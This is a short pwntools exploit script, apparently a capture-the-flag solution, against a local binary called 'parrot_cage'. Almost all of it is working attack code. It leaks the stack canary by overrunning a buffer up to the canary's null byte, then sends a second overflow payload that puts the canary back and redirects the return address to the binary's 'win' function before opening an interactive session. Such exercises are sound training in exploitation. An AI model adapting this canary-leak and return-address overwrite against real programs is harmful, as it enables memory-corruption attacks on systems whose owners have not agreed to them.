#!/usr/bin/env python3
from pwn import *

elf = context.binary = ELF('./parrot_cage', checksec=False)
context.gdb_binary = "pwndbg"
context.terminal = ["ptyxis","--"]

p = process(elf.path)

#gdb.attach(p)

OFFSET_TO_CANARY = 72
OFFSET_TO_RIP = 72+16

p.recvuntil(b"chatting.\n")

payload = flat(
    b"A"*OFFSET_TO_CANARY,
    b"B"
)

p.send(payload)
p.recvuntil(b"B")
canary = b"\x00" + p.recv(7)
canary = u64(canary)

log.info("Canary: " + hex(canary))

p.clean()

ret_gadget = 0x000000000040101a

payload2 = flat(
    b"bye" + b"A" * (OFFSET_TO_CANARY - 3),
    p64(canary),
    b"B"*8,
    p64(elf.sym["win"])
)
p.send(payload2)


p.interactive()